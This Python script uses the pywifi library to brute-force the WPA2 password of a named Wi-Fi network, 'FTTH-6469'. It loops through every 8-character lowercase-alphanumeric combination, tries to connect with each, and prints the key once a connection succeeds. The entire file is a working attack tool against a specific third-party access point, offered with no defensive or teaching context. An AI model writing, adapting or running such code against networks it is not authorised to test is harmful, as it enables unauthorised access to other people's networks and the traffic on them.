import pywifi
from pywifi import const
import time
import itertools
import string # Required to get letter/number sets

# ================= CONFIGURATION =================
INTERFACE_INDEX = 0  
TARGET_SSID = "FTTH-6469" 
# =================================================

def generate_smart_guesses():
    # This combines 'abcdefghijklmnopqrstuvwxyz' + '0123456789'
    charset = string.ascii_lowercase + string.digits
    
    # We start at 8 characters because WPA2 requires it
    for length in range(8, 9): 
        for guess in itertools.product(charset, repeat=length):
            yield "".join(guess)



def main():
    wifi = pywifi.PyWiFi()
    iface = wifi.interfaces()[INTERFACE_INDEX]
    
    print(f"[*] Starting Alpha-Numeric Brute-Force on: {TARGET_SSID}")
    print("[!] Warning: This adds billions of combinations.")
    
    gen = generate_smart_guesses()

    for pwd in gen:
        # The '\r' allows the terminal to update the same line
        print(f"[*] Current Attempt: {pwd}", end="\r")
        
        iface.disconnect()
        
        profile = pywifi.Profile()
        profile.ssid = TARGET_SSID
        profile.auth = const.AUTH_ALG_OPEN
        profile.akm.append(const.AKM_TYPE_WPA2PSK)
        profile.cipher = const.CIPHER_TYPE_CCMP
        profile.key = pwd

        iface.remove_all_network_profiles()
        tmp_profile = iface.add_network_profile(profile)
        
        iface.connect(tmp_profile)
        
        # Handshake timing - do not set below 4 seconds on Windows
        time.sleep(4.5) 

        if iface.status() == const.IFACE_CONNECTED:
            print(f"\n[SUCCESS] Key Found: {pwd}")
            break

if __name__ == "__main__":
    main()